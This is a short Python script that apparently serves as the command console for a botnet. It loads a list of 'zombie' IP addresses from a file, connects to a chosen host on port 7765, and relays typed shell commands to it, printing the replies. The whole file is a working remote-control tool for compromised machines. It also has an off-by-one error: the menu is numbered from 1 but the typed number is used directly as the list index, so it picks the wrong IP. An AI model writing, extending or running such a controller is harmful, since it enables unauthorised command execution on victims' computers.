import socket
import sys

def get_zombie_list():

    f = open('zlist','r')
    x = f.read().split('\n')
    f.close()
    return x


#change these
offensive_s_p = 7765
self_ip = "127.0.0.1"

serv_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

print("available IPs:")

ips = get_zombie_list()

for i in range(0,len(ips)):

    print(f"{i+1}: {ips[i]}")

print("Enter the number corresponding to the IP you want to connect to:")

c_ip =ips[int(input())]
flag = False 
try:
    serv_sock.connect((c_ip,offensive_s_p))
    print("Connected successfully!")
    flag = True
except socket.timeout:
    print("Connection timed out.")
except ConnectionRefusedError:
    print("Connection refused — the server might be offline or port closed.")
except socket.gaierror:
    print("Invalid address or hostname.")
except Exception as e:
    print("Connection failed:", e)

if flag == False:

    sys.exit()

while True:

    command = input("$ ")
    


    serv_sock.send(command.encode())
    if command == "exit":
        break

    otpt = serv_sock.recv(100000000)

    print(otpt.decode())

serv_sock.close()

